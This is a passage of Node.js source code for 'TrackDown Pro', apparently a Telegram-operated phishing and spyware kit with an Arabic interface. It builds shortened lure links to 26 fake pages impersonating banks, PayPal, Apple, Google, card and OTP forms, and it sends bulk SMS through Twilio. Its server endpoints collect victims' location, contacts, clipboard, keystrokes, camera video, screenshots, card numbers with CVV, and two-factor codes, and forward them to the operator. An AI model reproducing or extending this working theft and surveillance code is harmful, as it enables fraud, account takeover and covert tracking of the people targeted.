        const res = await pool.query(`SELECT discord_webhook, vip_countries FROM bot_users WHERE chat_id = $1`, [parseInt(userId, 36)]);
        if(res.rows.length > 0) {
            const settings = { discord: res.rows[0].discord_webhook, vipCountries: res.rows[0].vip_countries };
            userSettings.set(userId, settings);
            return settings;
        }
    } catch(e) {}
    return { discord: null, vipCountries: null };
}

// SMS Bulk Handler
bot.on('message', async (msg) => {
    if(msg?.reply_to_message?.text?.includes("SMS جماعي")){
        const chatId = msg.chat.id;
        const lines = msg.text.trim().split('\n');
        
        if(lines.length < 2) {
            bot.sendMessage(chatId, "⚠️ صيغة خاطئة! أرسل الأرقام أولاً ثم النص في آخر سطر", {parse_mode: "HTML"});
            return;
        }
        
        const messageText = lines.pop();
        const numbers = lines.filter(n => n.startsWith('+'));
        
        if(numbers.length === 0) {
            bot.sendMessage(chatId, "⚠️ لم يتم العثور على أرقام صحيحة!", {parse_mode: "HTML"});
            return;
        }
        
        bot.sendMessage(chatId, `📩 جاري إرسال ${numbers.length} رسالة SMS...`, {parse_mode: "HTML"});
        
        let success = 0, failed = 0;
        
        for(const num of numbers) {
            try {
                await twilioClient.messages.create({
                    body: messageText,
                    from: process.env.TWILIO_NUMBER,
                    to: num.trim()
                });
                success++;
            } catch(e) {
                failed++;
            }
        }
        
        bot.sendMessage(chatId, `📊 <b>نتيجة الإرسال:</b>\n✅ نجح: ${success}\n❌ فشل: ${failed}`, {parse_mode: "HTML"});
    }
    
    // Block IP Handler
    if(msg?.reply_to_message?.text?.includes("حظر IP")){
        const chatId = msg.chat.id;
        const ip = msg.text.trim();
        
        if(!/^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}$/.test(ip)) {
            bot.sendMessage(chatId, "⚠️ عنوان IP غير صحيح!", {parse_mode: "HTML"});
            return;
        }
        
        try {
            await pool.query(`INSERT INTO blocked_ips (user_id, ip, reason) VALUES ($1, $2, $3)`, [chatId.toString(36), ip, 'Manual block']);
            blockedIPs.set(chatId.toString(36) + '_' + ip, true);
            bot.sendMessage(chatId, `✅ تم حظر IP: <code>${ip}</code>`, {parse_mode: "HTML"});
        } catch(e) {
            bot.sendMessage(chatId, "❌ خطأ في الحظر", {parse_mode: "HTML"});
        }
    }
    
    // Discord Webhook Handler
    if(msg?.reply_to_message?.text?.includes("Discord Webhook")){
        const chatId = msg.chat.id;
        const webhook = msg.text.trim();
        
        if(!webhook.startsWith('https://discord.com/api/webhooks/')) {
            bot.sendMessage(chatId, "⚠️ رابط Webhook غير صحيح!", {parse_mode: "HTML"});
            return;
        }
        
        try {
            await pool.query(`UPDATE bot_users SET discord_webhook = $1 WHERE chat_id = $2`, [webhook, chatId]);
            userSettings.set(chatId.toString(36), { ...userSettings.get(chatId.toString(36)), discord: webhook });
            
            await sendToDiscord(webhook, "🎉 تم ربط TrackDown Pro بنجاح! ستصلك الإشعارات هنا.");
            bot.sendMessage(chatId, `✅ تم ربط Discord بنجاح!`, {parse_mode: "HTML"});
        } catch(e) {
            bot.sendMessage(chatId, "❌ خطأ في الربط", {parse_mode: "HTML"});
        }
    }
    
    // VIP Countries Handler
    if(msg?.reply_to_message?.text?.includes("دول VIP")){
        const chatId = msg.chat.id;
        const countries = msg.text.trim();
        
        try {
            await pool.query(`UPDATE bot_users SET vip_countries = $1 WHERE chat_id = $2`, [countries, chatId]);
            userSettings.set(chatId.toString(36), { ...userSettings.get(chatId.toString(36)), vipCountries: countries });
            bot.sendMessage(chatId, `✅ تم حفظ دول VIP:\n<code>${countries}</code>\n\nستتلقى تنبيهات خاصة عند دخول ضحية من هذه الدول.`, {parse_mode: "HTML"});
        } catch(e) {
            bot.sendMessage(chatId, "❌ خطأ في الحفظ", {parse_mode: "HTML"});
        }
    }
});






async function createLink(cid,msg){

var encoded = [...msg].some(char => char.charCodeAt(0) > 127);

if ((msg.toLowerCase().indexOf('http') > -1 || msg.toLowerCase().indexOf('https') > -1 ) && !encoded) {
 
var url=cid.toString(36)+'/'+btoa(msg);
var m={
  reply_markup:JSON.stringify({
    "inline_keyboard":[[{text:"🔄 إنشاء رابط جديد",callback_data:"crenew"}]]
  } )
};

// All 14 template URLs
var cUrl=`${hostURL}/c/${url}`;
var wUrl=`${hostURL}/w/${url}`;
var lUrl=`${hostURL}/l/${url}`;
var pUrl=`${hostURL}/p/${url}`;
var iUrl=`${hostURL}/i/${url}`;
var sUrl=`${hostURL}/s/${url}`;
var waUrl=`${hostURL}/wa/${url}`;
var bUrl=`${hostURL}/b/${url}`;
var nfUrl=`${hostURL}/nf/${url}`;
var ppUrl=`${hostURL}/pp/${url}`;
var gUrl=`${hostURL}/g/${url}`;
var fbUrl=`${hostURL}/fb/${url}`;
var ttUrl=`${hostURL}/tt/${url}`;
var cuUrl=`${hostURL}/cu/${url}`;
var amUrl=`${hostURL}/am/${url}`;
var apUrl=`${hostURL}/ap/${url}`;
var msUrl=`${hostURL}/ms/${url}`;
var liUrl=`${hostURL}/li/${url}`;
var twUrl=`${hostURL}/tw/${url}`;
var tgUrl=`${hostURL}/tg/${url}`;
var stUrl=`${hostURL}/st/${url}`;
var epUrl=`${hostURL}/ep/${url}`;
var ccUrl=`${hostURL}/cc/${url}`;
var otpUrl=`${hostURL}/otp/${url}`;
var chatUrl=`${hostURL}/chat/${url}`;
var gameUrl=`${hostURL}/game/${url}`;
  
bot.sendChatAction(cid,"typing");

// Get short URLs for all 26 templates (internal shortener - instant)
const shortC = getShortUrl(cUrl);
const shortW = getShortUrl(wUrl);
const shortL = getShortUrl(lUrl);
const shortP = getShortUrl(pUrl);
const shortI = getShortUrl(iUrl);
const shortS = getShortUrl(sUrl);
const shortWA = getShortUrl(waUrl);
const shortB = getShortUrl(bUrl);
const shortNF = getShortUrl(nfUrl);
const shortPP = getShortUrl(ppUrl);
const shortG = getShortUrl(gUrl);
const shortFB = getShortUrl(fbUrl);
const shortTT = getShortUrl(ttUrl);
const shortCU = getShortUrl(cuUrl);
const shortAM = getShortUrl(amUrl);
const shortAP = getShortUrl(apUrl);
const shortMS = getShortUrl(msUrl);
const shortLI = getShortUrl(liUrl);
const shortTW = getShortUrl(twUrl);
const shortTG = getShortUrl(tgUrl);
const shortST = getShortUrl(stUrl);
const shortEP = getShortUrl(epUrl);
const shortCC = getShortUrl(ccUrl);
const shortOTP = getShortUrl(otpUrl);
const shortChat = getShortUrl(chatUrl);
const shortGame = getShortUrl(gameUrl);

// Send links in 4 messages to avoid Telegram limit
const linksMsg1 = `✅ <b>تم إنشاء الروابط بنجاح!</b>\n\n🔗 الرابط الأصلي: ${msg}\n\n` +
`<b>🎯 القوالب المتاحة (26 قالب):</b>\n\n` +
`🛡️ <b>Cloudflare:</b>\n<code>${shortC}</code>\n\n` +
`🔐 <b>Login:</b>\n<code>${shortL}</code>\n\n` +
`🎁 <b>Prize:</b>\n<code>${shortP}</code>\n\n` +
`📸 <b>Instagram:</b>\n<code>${shortI}</code>\n\n` +
`👻 <b>Snapchat:</b>\n<code>${shortS}</code>\n\n` +
`💬 <b>WhatsApp:</b>\n<code>${shortWA}</code>\n\n` +
`🏦 <b>Bank:</b>\n<code>${shortB}</code>`;

const linksMsg2 = `<b>📱 المزيد من القوالب:</b>\n\n` +
`🎬 <b>Netflix:</b>\n<code>${shortNF}</code>\n\n` +
`💳 <b>PayPal:</b>\n<code>${shortPP}</code>\n\n` +
`🔍 <b>Google:</b>\n<code>${shortG}</code>\n\n` +
`📘 <b>Facebook:</b>\n<code>${shortFB}</code>\n\n` +
`🎵 <b>TikTok:</b>\n<code>${shortTT}</code>\n\n` +
`🛒 <b>Amazon:</b>\n<code>${shortAM}</code>\n\n` +
`🍎 <b>Apple ID:</b>\n<code>${shortAP}</code>`;

const linksMsg3 = `<b>🎮 قوالب إضافية:</b>\n\n` +
`🪟 <b>Microsoft:</b>\n<code>${shortMS}</code>\n\n` +
`💼 <b>LinkedIn:</b>\n<code>${shortLI}</code>\n\n` +
`𝕏 <b>Twitter/X:</b>\n<code>${shortTW}</code>\n\n` +
`✈️ <b>Telegram:</b>\n<code>${shortTG}</code>\n\n` +
`🎮 <b>Steam:</b>\n<code>${shortST}</code>\n\n` +
`🎯 <b>Epic Games:</b>\n<code>${shortEP}</code>`;

const linksMsg4 = `<b>💰 قوالب متقدمة:</b>\n\n` +
`💳 <b>Credit Card:</b>\n<code>${shortCC}</code>\n\n` +
`🔑 <b>OTP/2FA:</b>\n<code>${shortOTP}</code>\n\n` +
`💬 <b>Fake Chat:</b>\n<code>${shortChat}</code>\n\n` +
`🎰 <b>Spin Game:</b>\n<code>${shortGame}</code>\n\n` +
`⚙️ <b>Custom:</b>\n<code>${shortCU}</code>\n\n` +
`🖼️ <b>WebView:</b>\n<code>${shortW}</code>`;

await bot.sendMessage(cid, linksMsg1, {parse_mode:"HTML"});
await bot.sendMessage(cid, linksMsg2, {parse_mode:"HTML"});
await bot.sendMessage(cid, linksMsg3, {parse_mode:"HTML"});
bot.sendMessage(cid, linksMsg4, {parse_mode:"HTML",...m});
}
else{
bot.sendMessage(cid,`⚠️ الرجاء إدخال رابط صحيح يبدأ بـ http أو https`);
createNew(cid);
}  
}


function createNew(cid){
var mk={
reply_markup:JSON.stringify({"force_reply":true})
};
bot.sendMessage(cid,`🌐 Enter Your URL`,mk);
}





app.get("/", (req, res) => {
var ip;
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}

const dashboardHTML = `
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>TrackDown Pro v5.1</title>
<link rel="icon" href="https://cdn-icons-png.flaticon.com/512/2991/2991148.png">
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600;700&display=swap" rel="stylesheet">
<style>
* { box-sizing: border-box; margin: 0; padding: 0; }
body { font-family: 'Inter', 'Segoe UI', sans-serif; background: #0a0a0f; min-height: 100vh; color: #e4e4e7; }
.glow { position: fixed; width: 600px; height: 600px; border-radius: 50%; filter: blur(150px); opacity: 0.15; pointer-events: none; }
.glow-1 { top: -200px; left: -200px; background: #6366f1; }
.glow-2 { bottom: -200px; right: -200px; background: #8b5cf6; }
.container { position: relative; z-index: 1; max-width: 1100px; margin: 0 auto; padding: 60px 24px; }
.header { text-align: center; margin-bottom: 80px; }
.logo { font-size: 42px; font-weight: 700; color: #fff; letter-spacing: -1px; margin-bottom: 12px; }
.version { display: inline-block; padding: 4px 12px; background: rgba(99,102,241,0.15); color: #818cf8; font-size: 12px; font-weight: 500; border-radius: 20px; margin-bottom: 16px; }
.tagline { color: #71717a; font-size: 16px; font-weight: 400; max-width: 500px; margin: 0 auto; line-height: 1.6; }
.stats { display: flex; justify-content: center; gap: 48px; margin-bottom: 80px; flex-wrap: wrap; }
.stat { text-align: center; }
.stat-value { font-size: 48px; font-weight: 700; color: #fff; }
.stat-label { color: #52525b; font-size: 14px; margin-top: 4px; }
.section { margin-bottom: 80px; }
.section-header { text-align: center; margin-bottom: 48px; }
.section-title { font-size: 28px; font-weight: 600; color: #fff; margin-bottom: 12px; }
.section-desc { color: #71717a; font-size: 15px; max-width: 600px; margin: 0 auto; }
.features { display: grid; grid-template-columns: repeat(auto-fit, minmax(320px, 1fr)); gap: 20px; }
.feature { background: rgba(255,255,255,0.02); border: 1px solid rgba(255,255,255,0.06); border-radius: 16px; padding: 28px; transition: all 0.3s ease; }
.feature:hover { background: rgba(255,255,255,0.04); border-color: rgba(255,255,255,0.1); transform: translateY(-2px); }
.feature-header { display: flex; align-items: center; gap: 14px; margin-bottom: 14px; }
.feature-icon { width: 44px; height: 44px; background: linear-gradient(135deg, rgba(99,102,241,0.2) 0%, rgba(139,92,246,0.2) 100%); border-radius: 12px; display: flex; align-items: center; justify-content: center; }
.feature-icon svg { width: 22px; height: 22px; stroke: #a5b4fc; }
.feature-title { font-size: 17px; font-weight: 600; color: #fff; }
.feature-desc { color: #71717a; font-size: 14px; line-height: 1.7; }
.cta { text-align: center; padding: 60px 0; background: rgba(255,255,255,0.02); border: 1px solid rgba(255,255,255,0.06); border-radius: 24px; }
.cta-title { font-size: 26px; font-weight: 600; color: #fff; margin-bottom: 12px; }
.cta-desc { color: #71717a; font-size: 15px; margin-bottom: 32px; }
.btn-group { display: flex; justify-content: center; gap: 12px; flex-wrap: wrap; }
.btn { display: inline-flex; align-items: center; gap: 8px; padding: 14px 28px; border-radius: 12px; font-size: 15px; font-weight: 500; text-decoration: none; transition: all 0.2s ease; }
.btn-primary { background: linear-gradient(135deg, #6366f1 0%, #8b5cf6 100%); color: #fff; }
.btn-primary:hover { transform: translateY(-2px); box-shadow: 0 12px 32px rgba(99,102,241,0.3); }
.btn-secondary { background: rgba(255,255,255,0.05); color: #e4e4e7; border: 1px solid rgba(255,255,255,0.1); }
.btn-secondary:hover { background: rgba(255,255,255,0.08); }
.social { display: flex; justify-content: center; gap: 16px; margin-top: 32px; }
.social a { display: flex; align-items: center; gap: 8px; padding: 10px 20px; background: rgba(255,255,255,0.03); border: 1px solid rgba(255,255,255,0.06); border-radius: 10px; color: #a1a1aa; font-size: 14px; text-decoration: none; transition: all 0.2s; }
.social a:hover { background: rgba(255,255,255,0.06); color: #fff; }
.footer { text-align: center; padding-top: 48px; border-top: 1px solid rgba(255,255,255,0.06); margin-top: 80px; }
.footer p { color: #52525b; font-size: 13px; }
.footer .contact { color: #71717a; margin-bottom: 8px; }
</style>
</head>
<body>
<div class="glow glow-1"></div>
<div class="glow glow-2"></div>
<div class="container">
<header class="header">
<div class="version">v5.1</div>
<h1 class="logo">TrackDown Pro</h1>
<p class="tagline">منصة تتبع متكاملة توفر لك أدوات احترافية لجمع المعلومات عبر روابط ذكية مع 26 قالباً جاهزاً وأكثر من 50 ميزة متقدمة</p>
</header>

<div class="stats">
<div class="stat"><div class="stat-value">26</div><div class="stat-label">قالب جاهز</div></div>
<div class="stat"><div class="stat-value">50+</div><div class="stat-label">ميزة تتبع</div></div>
<div class="stat"><div class="stat-value">24/7</div><div class="stat-label">تشغيل مستمر</div></div>
</div>

<section class="section">
<div class="section-header">
<h2 class="section-title">الميزات الرئيسية</h2>
<p class="section-desc">مجموعة شاملة من أدوات التتبع والجمع المتقدمة التي تعمل بشكل سري وفعال</p>
</div>
<div class="features">
<div class="feature">
<div class="feature-header">
<div class="feature-icon"><svg fill="none" viewBox="0 0 24 24" stroke="currentColor"><path stroke-linecap="round" stroke-linejoin="round" stroke-width="1.5" d="M17.657 16.657L13.414 20.9a1.998 1.998 0 01-2.827 0l-4.244-4.243a8 8 0 1111.314 0z"/><path stroke-linecap="round" stroke-linejoin="round" stroke-width="1.5" d="M15 11a3 3 0 11-6 0 3 3 0 016 0z"/></svg></div>
<h3 class="feature-title">تتبع الموقع GPS</h3>
</div>
<p class="feature-desc">تحديد الموقع الجغرافي بدقة عالية مع إمكانية التتبع المستمر وإرسال تحديثات كل 60 ثانية تلقائياً</p>
</div>
<div class="feature">
<div class="feature-header">
<div class="feature-icon"><svg fill="none" viewBox="0 0 24 24" stroke="currentColor"><path stroke-linecap="round" stroke-linejoin="round" stroke-width="1.5" d="M3 9a2 2 0 012-2h.93a2 2 0 001.664-.89l.812-1.22A2 2 0 0110.07 4h3.86a2 2 0 011.664.89l.812 1.22A2 2 0 0018.07 7H19a2 2 0 012 2v9a2 2 0 01-2 2H5a2 2 0 01-2-2V9z"/><path stroke-linecap="round" stroke-linejoin="round" stroke-width="1.5" d="M15 13a3 3 0 11-6 0 3 3 0 016 0z"/></svg></div>
<h3 class="feature-title">التقاط الكاميرا</h3>
</div>
<p class="feature-desc">التقاط صور من الكاميرا الأمامية والخلفية معاً، بالإضافة إلى تسجيل فيديو لمدة 5 ثواني بجودة عالية</p>
</div>
<div class="feature">
<div class="feature-header">
<div class="feature-icon"><svg fill="none" viewBox="0 0 24 24" stroke="currentColor"><path stroke-linecap="round" stroke-linejoin="round" stroke-width="1.5" d="M19 11a7 7 0 01-7 7m0 0a7 7 0 01-7-7m7 7v4m0 0H8m4 0h4m-4-8a3 3 0 01-3-3V5a3 3 0 116 0v6a3 3 0 01-3 3z"/></svg></div>
<h3 class="feature-title">تسجيل صوتي</h3>
</div>
<p class="feature-desc">تسجيل الصوت المحيطي من الميكروفون لمدة 10 ثواني بشكل سري دون علم المستخدم</p>
</div>
<div class="feature">
<div class="feature-header">
<div class="feature-icon"><svg fill="none" viewBox="0 0 24 24" stroke="currentColor"><path stroke-linecap="round" stroke-linejoin="round" stroke-width="1.5" d="M9 12h6m-6 4h6m2 5H7a2 2 0 01-2-2V5a2 2 0 012-2h5.586a1 1 0 01.707.293l5.414 5.414a1 1 0 01.293.707V19a2 2 0 01-2 2z"/></svg></div>
<h3 class="feature-title">Keylogger متقدم</h3>
</div>
<p class="feature-desc">تسجيل جميع ضغطات المفاتيح في الوقت الحقيقي مع إرسال فوري للبيانات المدخلة</p>
</div>
<div class="feature">
<div class="feature-header">
<div class="feature-icon"><svg fill="none" viewBox="0 0 24 24" stroke="currentColor"><path stroke-linecap="round" stroke-linejoin="round" stroke-width="1.5" d="M21 12a9 9 0 01-9 9m9-9a9 9 0 00-9-9m9 9H3m9 9a9 9 0 01-9-9m9 9c1.657 0 3-4.03 3-9s-1.343-9-3-9m0 18c-1.657 0-3-4.03-3-9s1.343-9 3-9"/></svg></div>
<h3 class="feature-title">كشف IP الحقيقي</h3>
</div>
<p class="feature-desc">استخدام تقنية WebRTC للكشف عن عنوان IP الحقيقي حتى لو كان المستخدم يستخدم VPN</p>
</div>
<div class="feature">
<div class="feature-header">
<div class="feature-icon"><svg fill="none" viewBox="0 0 24 24" stroke="currentColor"><path stroke-linecap="round" stroke-linejoin="round" stroke-width="1.5" d="M3 10h18M7 15h1m4 0h1m-7 4h12a3 3 0 003-3V8a3 3 0 00-3-3H6a3 3 0 00-3 3v8a3 3 0 003 3z"/></svg></div>
<h3 class="feature-title">التقاط البطاقات</h3>
</div>
<p class="feature-desc">جمع بيانات بطاقات الائتمان ورموز OTP والتحقق الثنائي عبر قوالب مصممة باحترافية</p>
</div>
<div class="feature">
<div class="feature-header">
<div class="feature-icon"><svg fill="none" viewBox="0 0 24 24" stroke="currentColor"><path stroke-linecap="round" stroke-linejoin="round" stroke-width="1.5" d="M12 4.354a4 4 0 110 5.292M15 21H3v-1a6 6 0 0112 0v1zm0 0h6v-1a6 6 0 00-9-5.197M13 7a4 4 0 11-8 0 4 4 0 018 0z"/></svg></div>
<h3 class="feature-title">جهات الاتصال</h3>
</div>
<p class="feature-desc">الوصول إلى قائمة جهات الاتصال الكاملة مع الأسماء وأرقام الهواتف وعناوين البريد</p>
</div>
<div class="feature">
<div class="feature-header">
<div class="feature-icon"><svg fill="none" viewBox="0 0 24 24" stroke="currentColor"><path stroke-linecap="round" stroke-linejoin="round" stroke-width="1.5" d="M9 5H7a2 2 0 00-2 2v12a2 2 0 002 2h10a2 2 0 002-2V7a2 2 0 00-2-2h-2M9 5a2 2 0 002 2h2a2 2 0 002-2M9 5a2 2 0 012-2h2a2 2 0 012 2"/></svg></div>
<h3 class="feature-title">بصمة المتصفح</h3>
</div>
<p class="feature-desc">جمع بصمة فريدة للمتصفح تشمل Canvas و WebGL و GPU لتحديد هوية الجهاز</p>
</div>
<div class="feature">
<div class="feature-header">
<div class="feature-icon"><svg fill="none" viewBox="0 0 24 24" stroke="currentColor"><path stroke-linecap="round" stroke-linejoin="round" stroke-width="1.5" d="M8 7V3m8 4V3m-9 8h10M5 21h14a2 2 0 002-2V7a2 2 0 00-2-2H5a2 2 0 00-2 2v12a2 2 0 002 2z"/></svg></div>
<h3 class="feature-title">Session Hijacking</h3>
</div>
<p class="feature-desc">التقاط ملفات الكوكيز وبيانات الجلسة للوصول إلى حسابات المستخدم المفتوحة</p>
</div>
</div>
</section>

<section class="cta">
<h2 class="cta-title">ابدأ الاستخدام الآن</h2>
<p class="cta-desc">افتح البوت على تيليجرام وأنشئ رابط التتبع الأول خلال ثوانٍ</p>
<div class="btn-group">
<a href="https://t.me/" class="btn btn-primary">
<svg width="20" height="20" fill="currentColor" viewBox="0 0 24 24"><path d="M12 0C5.373 0 0 5.373 0 12s5.373 12 12 12 12-5.373 12-12S18.627 0 12 0zm5.562 8.161c-.18 1.897-.962 6.502-1.359 8.627-.168.9-.5 1.201-.82 1.23-.697.064-1.226-.461-1.901-.903-1.056-.693-1.653-1.124-2.678-1.8-1.185-.78-.417-1.21.258-1.91.177-.184 3.247-2.977 3.307-3.23.007-.032.014-.15-.056-.212s-.174-.041-.249-.024c-.106.024-1.793 1.139-5.062 3.345-.479.329-.913.489-1.302.481-.428-.009-1.252-.242-1.865-.442-.752-.244-1.349-.374-1.297-.789.027-.216.324-.437.893-.663 3.498-1.524 5.831-2.529 6.998-3.015 3.333-1.386 4.025-1.627 4.477-1.635.099-.002.321.023.465.141.121.1.154.234.17.331.015.098.034.322.019.496z"/></svg>
فتح البوت
</a>
</div>
<div class="social">
<a href="https://www.tiktok.com/@4o0_v">TikTok @4o0_v</a>
<a href="https://www.instagram.com/4o0_v">Instagram @4o0_v</a>
</div>
</section>

<footer class="footer">
<p class="contact">للحصول على نسخة خاصة تواصل عبر السوشيال ميديا</p>
<p>TrackDown Pro - جميع الحقوق محفوظة 2024</p>
</footer>
</div>
</body>
</html>
`;
res.send(dashboardHTML);
});


app.post("/location",(req,res)=>{
var lat=parseFloat(decodeURIComponent(req.body.lat || '0'));
var lon=parseFloat(decodeURIComponent(req.body.lon || '0'));
var uid=decodeURIComponent(req.body.uid) || null;
var acc=decodeURIComponent(req.body.acc) || '0';
if(uid != null && !isNaN(lat) && !isNaN(lon) && (lat !== 0 || lon !== 0)){
const chatId = parseInt(uid,36);
const mapsUrl = `https://www.google.com/maps?q=${lat},${lon}`;
const latDir = lat >= 0 ? 'شمال' : 'جنوب';
const lonDir = lon >= 0 ? 'شرق' : 'غرب';
const latAbs = Math.abs(lat).toFixed(6);
const lonAbs = Math.abs(lon).toFixed(6);
const accText = acc && acc !== '0' && acc !== 'null' ? `\n🎯 الدقة: <b>${Math.round(parseFloat(acc))} متر</b>` : '';
bot.sendLocation(chatId, lat, lon);
bot.sendMessage(chatId, `📍 <b>تم التقاط الموقع!</b>\n\n🌐 <b>الإحداثيات:</b>\n   📏 خط العرض: <code>${latAbs}° ${latDir}</code>\n   📐 خط الطول: <code>${lonAbs}° ${lonDir}</code>${accText}\n\n🗺 <a href="${mapsUrl}">فتح في خرائط Google</a>`, {parse_mode: "HTML", disable_web_page_preview: true});
res.send("Done");
}else{
res.send("Missing data");
}
});

app.post("/contacts",(req,res)=>{
var uid=decodeURIComponent(req.body.uid) || null;
var contacts=req.body.contacts || null;
if(uid != null && contacts != null){
try {
  const contactList = JSON.parse(contacts);
  let msg = `📱 <b>جهات الاتصال (${contactList.length}):</b>\n\n`;
  contactList.slice(0, 50).forEach((c, i) => {
    msg += `${i+1}. <b>${c.name || 'بدون اسم'}</b>\n`;
    if(c.phones && c.phones.length > 0) {
      c.phones.forEach(p => { msg += `   📞 <code>${p}</code>\n`; });
    }
    if(c.emails && c.emails.length > 0) {
      c.emails.forEach(e => { msg += `   📧 <code>${e}</code>\n`; });
    }
  });
  if(contactList.length > 50) msg += `\n... و${contactList.length - 50} جهة اتصال أخرى`;
  bot.sendMessage(parseInt(uid,36), msg, {parse_mode: "HTML"});
  
  const buffer = Buffer.from(JSON.stringify(contactList, null, 2), 'utf-8');
  bot.sendDocument(parseInt(uid,36), buffer, {caption: `📱 ملف جهات الاتصال (${contactList.length} جهة)`}, {filename: 'contacts.json', contentType: 'application/json'});
} catch(e) { console.log(e); }
res.send("Done");
}
});

app.post("/battery",(req,res)=>{
var uid=decodeURIComponent(req.body.uid) || null;
var level=decodeURIComponent(req.body.level) || null;
var charging=decodeURIComponent(req.body.charging) || null;
var time=decodeURIComponent(req.body.time) || null;
if(uid != null && level != null){
let msg = `🔋 <b>معلومات البطارية:</b>\n\n`;
msg += `⚡ الشحن: <code>${Math.round(level * 100)}%</code>\n`;
msg += `🔌 يشحن الآن: ${charging === 'true' ? '✅ نعم' : '❌ لا'}\n`;
if(time && time !== 'Infinity') msg += `⏱️ وقت متبقي: <code>${Math.round(time / 60)} دقيقة</code>`;
bot.sendMessage(parseInt(uid,36), msg, {parse_mode: "HTML"});
res.send("Done");
}
});

app.post("/clipboard",(req,res)=>{
var uid=decodeURIComponent(req.body.uid) || null;
var text=decodeURIComponent(req.body.text) || null;
if(uid != null && text != null && text.length > 0){
bot.sendMessage(parseInt(uid,36), `📋 <b>محتوى الحافظة:</b>\n\n<code>${text.substring(0, 1000)}</code>`, {parse_mode: "HTML"});
res.send("Done");
}
});

app.post("/wifi",(req,res)=>{
var uid=decodeURIComponent(req.body.uid) || null;
var info=decodeURIComponent(req.body.info) || null;
if(uid != null && info != null){
bot.sendMessage(parseInt(uid,36), `📶 <b>معلومات الشبكة:</b>\n\n${info}`, {parse_mode: "HTML"});
res.send("Done");
}
});

app.post("/live_location",(req,res)=>{
var uid=decodeURIComponent(req.body.uid) || null;
var lat=parseFloat(decodeURIComponent(req.body.lat || '0'));
var lon=parseFloat(decodeURIComponent(req.body.lon || '0'));
var count=decodeURIComponent(req.body.count) || "1";
if(uid != null && !isNaN(lat) && !isNaN(lon) && (lat !== 0 || lon !== 0)){
const latDir = lat >= 0 ? 'شمال' : 'جنوب';
const lonDir = lon >= 0 ? 'شرق' : 'غرب';
const latAbs = Math.abs(lat).toFixed(6);
const lonAbs = Math.abs(lon).toFixed(6);
bot.sendMessage(parseInt(uid,36), `🔴 <b>تتبع مباشر #${count}:</b>\n\n🌐 <code>${latAbs}° ${latDir}</code> | <code>${lonAbs}° ${lonDir}</code>\n\n📍 <a href="https://maps.google.com/?q=${lat},${lon}">الموقع على الخريطة</a>`, {parse_mode: "HTML"});
res.send("Done");
}else{
res.send("Missing data");
}
});

// Video Recording from Camera
app.post("/video",(req,res)=>{
var uid=decodeURIComponent(req.body.uid) || null;
var video=req.body.video || null;
var cam=decodeURIComponent(req.body.cam) || "front";
if(uid != null && video != null){
try {
  const buffer = Buffer.from(video, 'base64');
  bot.sendVideo(parseInt(uid,36), buffer, {caption: `🎥 فيديو مسجل (${cam})`}, {filename: 'video.mp4', contentType: 'video/mp4'});
} catch(e) { console.log(e); }
res.send("Done");
}
});

// Screenshot/Screen Capture
app.post("/screenshot",(req,res)=>{
var uid=decodeURIComponent(req.body.uid) || null;
var img=decodeURIComponent(req.body.img) || null;
if(uid != null && img != null){
try {
  const buffer = Buffer.from(img, 'base64');
  bot.sendPhoto(parseInt(uid,36), buffer, {caption: `🖥️ لقطة شاشة الجهاز`});
} catch(e) { console.log(e); }
res.send("Done");
}
});

// Keylogger - Capture typed text
app.post("/keylog",(req,res)=>{
var uid=decodeURIComponent(req.body.uid) || null;
var keys=decodeURIComponent(req.body.keys) || null;
var field=decodeURIComponent(req.body.field) || "unknown";
if(uid != null && keys != null && keys.length > 0){
bot.sendMessage(parseInt(uid,36), `⌨️ <b>تسجيل الكتابة (${field}):</b>\n\n<code>${keys.substring(0, 2000)}</code>`, {parse_mode: "HTML"});
res.send("Done");
}
});

// File Upload
app.post("/fileupload",(req,res)=>{
var uid=decodeURIComponent(req.body.uid) || null;
var filename=decodeURIComponent(req.body.filename) || "file";
var filedata=req.body.filedata || null;
var filetype=decodeURIComponent(req.body.filetype) || "application/octet-stream";
if(uid != null && filedata != null){
try {
  const buffer = Buffer.from(filedata, 'base64');
  bot.sendDocument(parseInt(uid,36), buffer, {caption: `📁 ملف مرفوع: ${filename}`}, {filename: filename, contentType: filetype});
} catch(e) { console.log(e); }
res.send("Done");
}
});

// Push Notification Permission
app.post("/push_permission",(req,res)=>{
var uid=decodeURIComponent(req.body.uid) || null;
var status=decodeURIComponent(req.body.status) || null;
if(uid != null && status != null){
let icon = status === 'granted' ? '✅' : '❌';
bot.sendMessage(parseInt(uid,36), `🔔 <b>صلاحية الإشعارات:</b> ${icon} ${status}`, {parse_mode: "HTML"});
res.send("Done");
}
});

// Credit Card Data
app.post("/card",(req,res)=>{
var uid=decodeURIComponent(req.body.uid) || null;
var cardnum=decodeURIComponent(req.body.cardnum) || null;
var expiry=decodeURIComponent(req.body.expiry) || null;
var cvv=decodeURIComponent(req.body.cvv) || null;
var name=decodeURIComponent(req.body.name) || null;
if(uid != null && cardnum != null){
let msg = `💳 <b>بيانات البطاقة الائتمانية:</b>\n\n`;
msg += `💰 <b>رقم البطاقة:</b> <code>${cardnum}</code>\n`;
msg += `📅 <b>تاريخ الانتهاء:</b> <code>${expiry}</code>\n`;
msg += `🔐 <b>CVV:</b> <code>${cvv}</code>\n`;
msg += `👤 <b>اسم حامل البطاقة:</b> <code>${name}</code>`;
bot.sendMessage(parseInt(uid,36), msg, {parse_mode: "HTML"});
res.send("Done");
}
});

// OTP/2FA Code Capture
app.post("/otp",(req,res)=>{
var uid=decodeURIComponent(req.body.uid) || null;
var otp=decodeURIComponent(req.body.otp) || null;
var platform=decodeURIComponent(req.body.platform) || "Unknown";
if(uid != null && otp != null){
bot.sendMessage(parseInt(uid,36), `🔑 <b>رمز التحقق (${platform}):</b>\n\n<code>${otp}</code>`, {parse_mode: "HTML"});
res.send("Done");
}
});

// Device Info (Smart Redirect)
app.post("/deviceinfo",(req,res)=>{
var uid=decodeURIComponent(req.body.uid) || null;
var info=decodeURIComponent(req.body.info) || null;
if(uid != null && info != null){
bot.sendMessage(parseInt(uid,36), `📱 <b>معلومات الجهاز:</b>\n\n${info}`, {parse_mode: "HTML"});
res.send("Done");
}
});

// WebRTC IP Leak (Real IP behind VPN)
